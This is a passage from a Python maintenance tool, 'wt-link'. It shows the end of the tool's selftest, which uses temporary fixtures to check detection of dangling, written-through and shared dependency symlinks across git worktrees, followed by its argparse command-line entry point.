        with open(os.path.join(main, "Cargo.lock"), "a") as fh:
            fh.write("changed\n")
        with redirect_stdout(io.StringIO()) as _so, redirect_stderr(io.StringIO()) as se:
            rc = cmd_verify(wt)
        check(rc == 0 and "FINGERPRINT-DRIFT" in se.getvalue()
              and "Cargo.lock" in se.getvalue(),
              f"drift verify rc={rc} err={se.getvalue()!r}")

        # 15: the MAIN checkout's own dependency links (2026-12-12). verify
        # stops at the hop it owns, so a farm that an install inside a
        # symlinked worktree rewrote used to verify OK with every link
        # inside it dangling (easy-hydro-erp 2026-12-04, shittim-chest
        # 2026-12-12).
        # The root node_modules is where this fixture can stage a DEAD
        # farm: the earlier version-identity cases left live family links
        # under packages/webui, so a dangling link there is rightly only a
        # PARTIAL one.
        root_nm = os.path.join(main, "node_modules")
        farm = os.path.join(root_nm, ".pnpm", "x.tgz")
        gone_target = os.path.join(run, "removed-worktree", "node_modules",
                                   ".pnpm", "x")
        top_ok = os.path.join(root_nm, "top-ok")
        top_gone = os.path.join(root_nm, "top-gone")
        # the TOP LEVEL is its own slot: real farms carry most of their links
        # there, and a check that only looked under @scope and .bin would
        # miss them (an independent reviewer's probe survived on exactly
        # that hole).
        os.symlink(farm, top_ok)
        with redirect_stdout(io.StringIO()) as so, redirect_stderr(io.StringIO()) as se:
            rc = cmd_verify(wt)
        check(rc == 0 and "DEP-LINK" not in se.getvalue()
              and "cache link(s) verified" in so.getvalue(),
              f"a healthy farm must verify clean: rc={rc} err={se.getvalue()!r}")
        # no .bin anywhere in the fixture yet: an absent directory is not a
        # fault and must not be reported as unreadable
        # MUT:absent-is-quiet — dropping the isdir guard reds this check.
        check("WARN cannot list" not in se.getvalue(),
              f"an absent .bin must not warn: err={se.getvalue()!r}")

        # A DEAD farm: every link in one node_modules resolves nowhere. This
        # is the shape of both incidents (easy-hydro-erp 2026-12-04,
        # shittim-chest 2026-12-12: 25 of 25 links).
        # MUT:dead-farm-refusal — downgrading the dead farm to a warning reds
        # this check (rc stays 0 with every link dangling).
        os.remove(top_ok)
        os.symlink(gone_target, top_gone)
        with redirect_stdout(io.StringIO()) as _so, redirect_stderr(io.StringIO()) as se:
            rc = cmd_verify(wt)
        err = se.getvalue()
        check(rc == 1 and "DANGLING-DEP-LINK" in err and "dead farm" in err
              and "VERIFY-FAIL" in err
              and os.path.join("node_modules", "top-gone") in err,
              f"a dead farm must refuse: rc={rc} err={err!r}")
        # the culprit's path travels with the line
        check("removed-worktree" in err,
              f"the dangling line names its target: {err!r}")

        # A link that vanishes between the listing and the read is not
        # judged, and must not turn this dead farm into a partial one.
        # MUT:judged-denominator — counting the vanished link in the
        # denominator reds this check (rc drops to 0).
        skipme = os.path.join(root_nm, "top-skipme")
        os.symlink(farm, skipme)
        real_readlink = os.readlink
        def _readlink(path: str, _orig = real_readlink):
            if path.endswith("top-skipme"):
                raise OSError("vanished mid-scan")
            return _orig(path)
        os.readlink = _readlink
        try:
            with redirect_stdout(io.StringIO()) as _so, redirect_stderr(io.StringIO()) as se:
                rc = cmd_verify(wt)
            err = se.getvalue()
        finally:
            os.readlink = real_readlink
        os.remove(skipme)
        check(rc == 1 and "dead farm: 1 of 1 links; 1 vanished mid-scan" in err,
              f"an unjudged link must not dilute a dead farm: rc={rc} err={err!r}")

        # A worktree that really installed does not run on the main farm: a
        # dead farm is reported for it and never changes its exit code (the
        # file's IN-PLACE-INSTALL contract).
        # MUT:in-place-dead-farm — refusing an in-place worktree for the main
        # farm reds both checks below.
        lane_ip2 = _fresh_lane("slug-inplace-dead")
        os.remove(os.path.join(lane_ip2, "node_modules"))
        os.makedirs(os.path.join(lane_ip2, "node_modules", ".pnpm"), exist_ok=True)
        os.remove(os.path.join(lane_ip2, "packages", "webui", "node_modules"))
        os.makedirs(os.path.join(lane_ip2, "packages", "webui", "node_modules"),
                    exist_ok=True)
        with redirect_stdout(io.StringIO()) as _so, redirect_stderr(io.StringIO()) as se:
            rc = cmd_verify(lane_ip2)
        err = se.getvalue()
        check(rc == 0 and "dead farm" in err and "IN-PLACE-INSTALL" in err,
              f"a dead main farm must not refuse an in-place worktree: rc={rc} err={err!r}")
        with redirect_stdout(io.StringIO()) as _so, redirect_stderr(io.StringIO()) as se:
            rc = cmd_verify(lane_ip2, strict=True)
        check(rc == 0 and "dead farm" in se.getvalue(),
              f"--strict must not refuse an in-place worktree for the main farm: rc={rc} err={se.getvalue()!r}")

        # The exemption is per link, not per worktree: a MIXED worktree
        # (root node_modules still a link to the main checkout, one package
        # scope really installed) does run on the dead root farm, so it is
        # refused like any linked worktree.
        # MUT:mixed-shape — exempting a worktree whose package scope is
        # self-installed but whose root is still linked reds this check.
        lane_mix = _fresh_lane("slug-mixed")
        os.remove(os.path.join(lane_mix, "packages", "webui", "node_modules"))
        os.makedirs(os.path.join(lane_mix, "packages", "webui", "node_modules"),
                    exist_ok=True)
        with redirect_stdout(io.StringIO()) as _so, redirect_stderr(io.StringIO()) as se:
            rc = cmd_verify(lane_mix)
        err = se.getvalue()
        check(rc == 1 and "dead farm" in err and "reported, not refused" not in err,
              f"a mixed worktree that still links the dead root farm must be refused: rc={rc} err={err!r}")

        # A node_modules none of whose links could be read is never a silent
        # pass: it is reported as unread and stays a warning.
        # MUT:all-unread-silent — dropping the unread line reds this check.
        real_readlink = os.readlink
        def _readlink_all(path: str, _orig = real_readlink):
            if path.startswith(root_nm + os.sep):
                raise OSError("vanished mid-scan")
            return _orig(path)
        os.readlink = _readlink_all
        try:
            with redirect_stdout(io.StringIO()) as _so, redirect_stderr(io.StringIO()) as se:
                rc = cmd_verify(wt)
            err = se.getvalue()
            with redirect_stdout(io.StringIO()) as _so, redirect_stderr(io.StringIO()) as se2:
                rc_strict = cmd_verify(wt, strict=True)
            err_strict = se2.getvalue()
        finally:
            os.readlink = real_readlink
        check(rc == 0 and "could be read" in err and "dead farm" not in err,
              f"an all-unread farm must be reported as unread, not passed in silence: rc={rc} err={err!r}")
        check(rc_strict == 1 and "could be read" in err_strict,
              f"--strict must refuse an all-unread farm: rc={rc_strict} err={err_strict!r}")

        # A PARTIAL farm: some links dangle while the rest of that
        # node_modules is alive — a warning by default, a refusal strict.
        # MUT:top-level-slot — limiting the scan to @scope and .bin parents
        # reds this check: the TOP-LEVEL link is no longer reported.
        os.symlink(farm, top_ok)
        with redirect_stdout(io.StringIO()) as _so, redirect_stderr(io.StringIO()) as se:
            rc = cmd_verify(wt)
        err = se.getvalue()
        check(rc == 0 and "DANGLING-DEP-LINK" in err
              and os.path.join("node_modules", "top-gone") in err,
              f"a partial farm warns and keeps rc 0: rc={rc} err={err!r}")
        with redirect_stdout(io.StringIO()) as _so, redirect_stderr(io.StringIO()) as se:
            rc = cmd_verify(wt, strict=True)
        check(rc == 1 and "VERIFY-FAIL" in se.getvalue(),
              f"--strict must refuse a partial farm: rc={rc} err={se.getvalue()!r}")
        os.remove(top_gone)

        # a dangling shim link under .bin is the same disease, in its slot
        bin_dir = os.path.join(root_nm, ".bin")
        os.makedirs(bin_dir, exist_ok=True)
        dead_shim = os.path.join(bin_dir, "dead-shim")
        os.symlink(os.path.join(run, "nowhere", "shim"), dead_shim)
        with redirect_stdout(io.StringIO()) as _so, redirect_stderr(io.StringIO()) as se:
            rc = cmd_verify(wt)
        check(rc == 0 and os.path.join(".bin", "dead-shim") in se.getvalue(),
              f"a dangling .bin link must be reported: rc={rc} err={se.getvalue()!r}")
        os.remove(dead_shim)
        with redirect_stdout(io.StringIO()) as _so, redirect_stderr(io.StringIO()) as se:
            rc = cmd_verify(wt, strict=True)
        check(rc == 0 and "DEP-LINK" not in se.getvalue(),
              f"a clean farm verifies under --strict: rc={rc} err={se.getvalue()!r}")

        # An unreadable directory is reported, not read as clean.
        # MUT:unreadable-warn — swallowing the listing error reds this check.
        locked = os.path.join(root_nm, "@locked-scope")
        os.makedirs(locked, exist_ok=True)
        os.chmod(locked, 0o000)
        try:
            with redirect_stdout(io.StringIO()) as _so, redirect_stderr(io.StringIO()) as se:
                rc = cmd_verify(wt)
            err = se.getvalue()
        finally:
            os.chmod(locked, 0o755)
        check(rc == 0 and "WARN cannot list" in err and locked in err,
              f"an unreadable scope must warn: rc={rc} err={err!r}")

        # written-through: the target still exists but really lands under a
        # worktree root (the fixture's patched PREFIX)
        scope = os.path.join(main, "packages", "webui", "node_modules",
                             "@celestia-island")
        os.makedirs(scope, exist_ok=True)
        other = os.path.join(run, "base", "mainrepo", "slug-other",
                             "node_modules", ".pnpm", "y")
        os.makedirs(other, exist_ok=True)
        through = os.path.join(scope, "through")
        os.symlink(other, through)
        with redirect_stdout(io.StringIO()) as _so, redirect_stderr(io.StringIO()) as se:
            rc = cmd_verify(wt)
        check(rc == 0 and "WRITTEN-THROUGH-LINK" in se.getvalue(),
              f"a worktree-pointing link warns and keeps rc 0: rc={rc} err={se.getvalue()!r}")
        with redirect_stdout(io.StringIO()) as _so, redirect_stderr(io.StringIO()) as se:
            rc = cmd_verify(wt, strict=True)
        check(rc == 1 and "WRITTEN-THROUGH-LINK" in se.getvalue()
              and "VERIFY-FAIL" in se.getvalue(),
              f"--strict must refuse a worktree-pointing link: rc={rc} err={se.getvalue()!r}")
        os.remove(through)

        # 16: the deep scan (L14665, 2026-12-24). A LIVE write-through names
        # _worktree in the target while realpath folds through the worktree's
        # own node_modules symlink back into the main store, so the shallow
        # realpath check is blind until the worktree is removed; the raw
        # target is the only evidence while it lives.
        deep_store = os.path.join(root_nm, ".pnpm", "deep-pkg")
        os.makedirs(deep_store, exist_ok=True)
        deep_wt = os.path.join(run, "base", "_worktree", "mainrepo", "slug-deep")
        os.makedirs(deep_wt, exist_ok=True)
        os.symlink(root_nm, os.path.join(deep_wt, "node_modules"))
        deep_link = os.path.join(main, "packages", "webui", "node_modules", "deep-through")
        deep_target = os.path.relpath(
            os.path.join(deep_wt, "node_modules", ".pnpm", "deep-pkg"),
            os.path.dirname(deep_link))
        os.symlink(deep_target, deep_link)
        shallow = check_main_dep_links(main)
        check(not shallow[2],
              f"a live folded write-through must stay invisible to the shallow realpath scan: {shallow[2]}")
        deep_lines = check_main_deep_links(main)
        deep_rel = os.path.join("packages", "webui", "node_modules", "deep-through")
        check(len(deep_lines) == 1
              and deep_lines[0].startswith(deep_rel + " -> "),
              f"the deep scan must report the raw _worktree target: {deep_lines}")
        with redirect_stdout(io.StringIO()) as _so, redirect_stderr(io.StringIO()) as se:
            rc = cmd_verify(wt)
        err = se.getvalue()
        check(rc == 0 and "WRITTEN-THROUGH-DEEP" in err and "deep-through" in err
              and "WRITTEN-THROUGH-LINK" not in err,
              f"a live folded write-through warns under the deep label and keeps rc 0: rc={rc} err={err!r}")
        with redirect_stdout(io.StringIO()) as _so, redirect_stderr(io.StringIO()) as se:
            rc = cmd_verify(wt, strict=True)
        check(rc == 1 and "WRITTEN-THROUGH-DEEP" in se.getvalue()
              and "VERIFY-FAIL" in se.getvalue(),
              f"--strict must refuse a WRITTEN-THROUGH-DEEP link: rc={rc} err={se.getvalue()!r}")
        os.remove(deep_link)

        # negative controls for the walk: a substring is not a path component,
        # and the depth cap / prune list / .pnpm skip are farm_check's bounds.
        # The substring lives in a TARGET path component (and the link name):
        # "_worktree" only appears inside "my_worktree_pkg", never as a whole
        # component, so a substring-check mutation makes this report.
        sub_store = os.path.join(root_nm, ".pnpm", "my_worktree_pkg")
        os.makedirs(sub_store, exist_ok=True)
        sub_link = os.path.join(main, "packages", "webui", "node_modules", "my_worktree_pkg")
        os.symlink(sub_store, sub_link)
        sub_nm = os.path.join(main, "packages", "webui", "node_modules")
        check(sub_link in _deep_package_links(sub_nm),
              f"the substring negative link must be in the scanned package links: {sub_link}")
        check(check_main_deep_links(main) == [],
              f"a target whose only _worktree is inside my_worktree_pkg must not report: {check_main_deep_links(main)}")
        os.remove(sub_link)
        walk_repo = os.path.join(run, "deep-walk")
        deep_path = os.path.join(walk_repo, "_worktree", "mainrepo", "slug", "node_modules", "pkg")

        def _deep_walk_link(rel_dir: str, name: str) -> None:
            nm = os.path.join(walk_repo, rel_dir)
            os.makedirs(nm, exist_ok=True)
            os.symlink(deep_path, os.path.join(nm, name))

        _deep_walk_link(os.path.join("a", "b", "c", "d", "node_modules"), "at-cap")
        _deep_walk_link(os.path.join("a", "b", "c", "d", "e", "node_modules"), "too-deep")
        _deep_walk_link(os.path.join("dist", "node_modules"), "pruned")
        _deep_walk_link(os.path.join("node_modules", ".pnpm", "node_modules"), "hoisted")
        deep_walk = check_main_deep_links(walk_repo)
        at_cap_rel = os.path.join("a", "b", "c", "d", "node_modules", "at-cap")
        check(len(deep_walk) == 1 and deep_walk[0].startswith(at_cap_rel + " -> "),
              f"the deep walk must honour farm_check's depth cap, prune list and .pnpm skip: {deep_walk}")

        # Private dependency model: every lock root owns its node_modules;
        # no node_modules or target/deps cache symlinks are allowed.
        private_root = os.path.join(run, "private-fixture")
        os.makedirs(os.path.join(private_root, "packages", "webui", "node_modules"), exist_ok=True)
        os.makedirs(os.path.join(private_root, "node_modules"), exist_ok=True)
        os.makedirs(os.path.join(private_root, "target", "debug", "deps"), exist_ok=True)
        Path(os.path.join(private_root, "pnpm-lock.yaml")).write_text("lockfileMarker: 1\n")
        Path(os.path.join(private_root, "packages", "webui", "pnpm-lock.yaml")).write_text("lockfileMarker: 2\n")
        private_problems, private_roots = private_verify_problems(private_root, True)
        check(private_problems == [] and len(private_roots) == 2,
              f"private view with real node_modules must pass: {private_problems} roots={private_roots}")
        nested_nm = os.path.join(private_root, "packages", "webui", "node_modules")
        target_donor = os.path.join(run, "private-donor")
        os.makedirs(target_donor, exist_ok=True)
        import shutil
        shutil.rmtree(nested_nm)
        os.symlink(target_donor, nested_nm)
        private_problems, _ = private_verify_problems(private_root, True)
        check(any("PRIVATE-SHARED-LINK" in p and "packages/webui/node_modules" in p for p in private_problems),
              f"a nested node_modules symlink must fail the private gate: {private_problems}")
        os.remove(nested_nm)
        private_problems, _ = private_verify_problems(private_root, True)
        check(any("PRIVATE-NODE-MODULES-MISSING" in p and "packages/webui" in p for p in private_problems),
              f"a missing lock-root node_modules must fail the strict private gate: {private_problems}")
        private_problems, _ = private_verify_problems(private_root, False)
        check(private_problems == [],
              f"the symlink-only private gate must not demand node_modules: {private_problems}")
        target_deps = os.path.join(private_root, "target", "debug", "deps")
        shutil.rmtree(target_deps)
        os.symlink(target_donor, target_deps)
        private_problems, _ = private_verify_problems(private_root, False)
        check(any("PRIVATE-SHARED-LINK" in p and "target/debug/deps" in p for p in private_problems),
              f"a target/deps symlink must fail the private gate: {private_problems}")
        os.remove(target_deps)

        # 17: the CLI dispatch and the opt-in flags are the production entrypoint;
        # exercising the functions directly let each main() branch below be
        # deleted while the selftest stayed green.
        # MUT:private-target-symlink-gate -- a symlink at the top-level target
        # (not just target/<profile>/deps) must be refused.
        target_link_root = os.path.join(run, "private-target-link")
        os.makedirs(os.path.join(target_link_root, "node_modules"), exist_ok=True)
        Path(os.path.join(target_link_root, "pnpm-lock.yaml")).write_text("lockfileMarker: target\n")
        os.symlink(target_donor, os.path.join(target_link_root, "target"))
        private_problems, _ = private_verify_problems(target_link_root, False)
        check(any("PRIVATE-SHARED-LINK" in p and p.endswith("target -> " + target_donor) for p in private_problems),
              f"a top-level target symlink must fail the private gate: {private_problems}")

        def _run_main(argv: list[str]) -> tuple[int, str, str]:
            saved_argv = sys.argv
            sys.argv = ["wt-link", *argv]
            so, se = io.StringIO(), io.StringIO()
            try:
                with redirect_stdout(so), redirect_stderr(se):
                    try:
                        rc = globals()["main"]()
                    except SystemExit as exc:
                        rc = exc.code if isinstance(exc.code, int) else 1
            finally:
                sys.argv = saved_argv
            return rc, so.getvalue(), se.getvalue()

        # MUT:verify-private-cli-dispatch -- verify --private must reach the
        # private gate through main(), not fall back to legacy verify.
        cli_root = os.path.join(run, "cli-private")
        os.makedirs(os.path.join(cli_root, "node_modules"), exist_ok=True)
        Path(os.path.join(cli_root, "pnpm-lock.yaml")).write_text("lockfileMarker: cli\n")
        rc, out, err = _run_main(["verify", cli_root, "--private"])
        check(rc == 0 and "private dependency view" in out and "1 pnpm lock root(s)" in out,
              f"verify --private CLI must run the private gate: rc={rc} out={out!r} err={err!r}")
        # MUT:private-require-real-cli-flag -- the strict flag parsed from the
        # CLI must be passed through to cmd_verify_private.
        cli_missing = os.path.join(run, "cli-private-missing")
        os.makedirs(cli_missing, exist_ok=True)
        Path(os.path.join(cli_missing, "pnpm-lock.yaml")).write_text("lockfileMarker: missing\n")
        rc, out, err = _run_main(["verify", cli_missing, "--private"])
        check(rc == 0 and "private dependency view" in out and "0 shared cache link(s)" in out,
              f"verify --private without the strict flag must accept a missing node_modules: rc={rc} out={out!r} err={err!r}")
        rc, out, err = _run_main(["verify", cli_missing, "--private", "--require-real-node-modules"])
        check(rc == 1 and "PRIVATE-NODE-MODULES-MISSING" in err,
              f"verify --private --require-real-node-modules CLI must refuse a missing node_modules: rc={rc} err={err!r}")
        rc, out, err = _run_main(["verify", cli_root, "--private", "--require-real-node-modules"])
        check(rc == 0 and "private dependency view" in out,
              f"verify --private --require-real-node-modules CLI must pass with real node_modules: rc={rc} out={out!r} err={err!r}")

        # MUT:sweep-readonly-default -- default sweep CLI must be the read-only
        # report; deleting the branch would link the clean worktree below.
        sweep_clean = os.path.join(run, "base", "mainrepo", "slug2")
        _g(["worktree", "add", "-q", "-b", "slug2", sweep_clean], main)
        sweep_log = os.path.join(run, "sweep-default.log")
        rc, out, err = _run_main(["sweep", "--log", sweep_log])
        check(rc == 0 and "wt-link sweep (private read-only)" in out
              and "automatic linking disabled (use --legacy-link" in out,
              f"default sweep CLI must be the private read-only report: rc={rc} out={out!r} err={err!r}")
        check(not os.path.islink(os.path.join(sweep_clean, "node_modules"))
              and not os.path.islink(os.path.join(sweep_clean, "target")),
              "default sweep must not write cache links into a clean worktree")
        # MUT:sweep-legacy-link-flag -- --legacy-link must be parsed and reach
        # the legacy repair path.
        rc, out, err = _run_main(["sweep", "--log", sweep_log, "--legacy-link"])
        check(rc == 0 and "wt-link sweep (private read-only)" not in out and "candidate worktrees" in out,
              f"sweep --legacy-link CLI must run the legacy sweep: rc={rc} out={out!r} err={err!r}")
        check(os.path.islink(os.path.join(sweep_clean, "node_modules")),
              f"sweep --legacy-link must repair a clean worktree's links: out={out!r} err={err!r}")

        # MUT:worktree-legacy-link-flag -- worktree --legacy-link must be parsed
        # and passed to cmd_worktree; the default call stays a no-op.
        worktree_cli = os.path.join(run, "base", "mainrepo", "slug3")
        _g(["worktree", "add", "-q", "-b", "slug3", worktree_cli], main)
        rc, out, err = _run_main(["worktree", worktree_cli])
        check(rc == 0 and "automatic cache linking is disabled" in err
              and not os.path.islink(os.path.join(worktree_cli, "node_modules")),
              f"worktree CLI default must skip linking: rc={rc} err={err!r}")
        rc, out, err = _run_main(["worktree", worktree_cli, "--legacy-link"])
        check(rc == 0 and os.path.islink(os.path.join(worktree_cli, "node_modules")),
              f"worktree CLI --legacy-link must link the tree: rc={rc} out={out!r} err={err!r}")
    finally:
        PREFIX, MAIN_ROOT, WORKTREE_SEPS, LOCK_DIR, WORKTREE_PREFIXES = saved
        assert run.startswith(os.path.join(saved[0], "zz-selftest-wtlink")), run
        subprocess.run(["git", "-C", os.path.join(run, "mainrepo"),
                        "worktree", "remove", "--force",
                        os.path.join(run, "base", "mainrepo", "slug1")],
                       capture_output=True)
        import shutil
        shutil.rmtree(run, ignore_errors=True)
        try:
            os.rmdir(sandbox)
        except OSError:
            pass

    print(f"wt-link selftest: {ok} ok, {fail} fail")
    return 0 if fail == 0 else 1


def main() -> int:
    ap = argparse.ArgumentParser(prog="wt-link")
    sub = ap.add_subparsers(dest="mode", required=True)
    sw = sub.add_parser("sweep", help="private read-only fleet report (legacy repair with --legacy-link)")
    sw.add_argument("--log", default="/mnt/work/wt-link-sweep.log")
    sw.add_argument("--refresh-fingerprint", action="store_true",
                    help="(re)record the dependency fingerprint in every "
                         "verified worktree — deliberate operator action; "
                         "default sweep never writes into others' worktrees")
    sw.add_argument("--legacy-link", action="store_true",
                    help="repair and verify legacy shared-farm symlinks (opt-in only)")
    wt = sub.add_parser("worktree", help="automatic linking is disabled; --legacy-link repairs old farms")
    wt.add_argument("path")
    wt.add_argument("--legacy-link", action="store_true",
                    help="link one legacy shared-farm worktree explicitly")
    vf = sub.add_parser("verify", help="strictly verify one worktree's cache links")
    vf.add_argument("path")
    vf.add_argument("--strict", action="store_true",
                    help="refuse on VERSION-DRIFT as well (a worktree whose "
                         "installed family package version disagrees with its "
                         "own lockfile); default only warns, because an "
                         "un-merged branch bump is a legitimate state")
    vf.add_argument("--private", action="store_true",
                    help="verify the per-worktree private dependency view (no "
                         "shared node_modules/target symlinks)")
    vf.add_argument("--require-real-node-modules", action="store_true",
                    help="with --private: every pnpm-lock.yaml root must have a "
                         "real node_modules directory")
    st = sub.add_parser("selftest", help="offline assertions")
    args = ap.parse_args()
    if args.mode == "sweep":
        return cmd_sweep(args.log, args.refresh_fingerprint, legacy_link=args.legacy_link)
    if args.mode == "verify":
        if args.private:
            return cmd_verify_private(args.path, args.require_real_node_modules)
        return cmd_verify(args.path, strict = args.strict)
    if args.mode == "selftest":
        return cmd_selftest()
    return cmd_worktree(args.path, legacy_link=args.legacy_link)


if __name__ == "__main__":
    sys.exit(main())
